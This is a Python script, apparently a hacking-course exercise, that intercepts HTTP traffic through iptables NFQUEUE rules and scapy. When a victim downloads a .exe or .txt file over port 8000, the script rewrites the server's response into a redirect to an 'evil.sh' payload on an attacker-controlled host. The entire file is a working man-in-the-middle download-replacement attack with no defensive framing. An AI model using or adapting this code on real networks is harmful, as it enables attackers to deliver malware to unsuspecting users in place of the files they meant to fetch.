#!/usr/bin/env python3

import scapy.all as scapy
from scapy.layers.http import *
import netfilterqueue
import subprocess


def process_packet(packet):
    try:
        scapy_packet = scapy.IP(packet.get_payload())

        if scapy.Raw not in scapy_packet or scapy.TCP not in scapy_packet:
            return

        tcp = scapy_packet[scapy.TCP]
        raw = scapy_packet[scapy.Raw]
        if tcp.dport == 8000:
            print(f'[?] HTTP REQUEST')

            file_url = get_request_url(raw.load)
            if file_url and any(ext in file_url.lower() for ext in ('.exe', '.txt')):
                print(f'[+] DOWNLOAD: {file_url}')

                ack_list.append(tcp.ack)
            #scapy_packet.show()

        if tcp.sport == 8000:
            print(f'[!] HTTP RESPONSE')
            if tcp.seq in ack_list:
                print(f'[+] Replacing file...')
                ack_list.remove(tcp.seq)
                modified_load = b"HTTP/1.1 301 Moved Permanently\r\nLocation: http://192.168.13.136/evil/evil.sh\r\n\r\n"
                modified_packet = set_load(scapy_packet, modified_load)
                packet.set_payload(modified_packet)

            #scapy_packet.show()
    finally:
        packet.accept()

def get_request_url(raw):
    headers, separator, _ = raw.partition(b"\r\n\r\n")
    if not separator:
        return None

    lines = headers.split(b"\r\n")
    parts = lines[0].split(maxsplit=2)
    if len(parts) != 3 or parts[0] != b"GET" or not parts[2].startswith(b"HTTP/"):
        return None

    target = parts[1].decode("ascii", errors="replace")

    # A proxy request may already contain the full URL.
    if target.startswith(("http://", "https://")):
        return target

    if not target.startswith("/"):
        return None

    for line in lines[1:]:
        name, colon, value = line.partition(b":")
        if colon and name.lower() == b"host":
            host = value.strip().decode("ascii", errors="replace")
            return f"http://{host}{target}"

    return None

def set_load(packet, load):
    packet[scapy.Raw].load = load
    del packet[scapy.IP].len
    del packet[scapy.IP].chksum
    del packet[scapy.TCP].chksum
    return bytes(packet)

def set_tables():
    print(f'[+] Setting tables...')
    for chain in ('FORWARD', 'OUTPUT', 'INPUT'):
        subprocess.call(['iptables', '-I', chain, '-j', 'NFQUEUE', '--queue-num', '0'])

def restore_tables():
    print('[+] Restoring tables...')
    for chain in ('FORWARD', 'OUTPUT', 'INPUT'):
        subprocess.call(['iptables', '-D', chain, '-j', 'NFQUEUE', '--queue-num', '0'])

if __name__ == "__main__":
    set_tables()
    try:
        ack_list = []
        queue = netfilterqueue.NetfilterQueue()
        queue.bind(0, process_packet)
        queue.run()
    finally:
        restore_tables()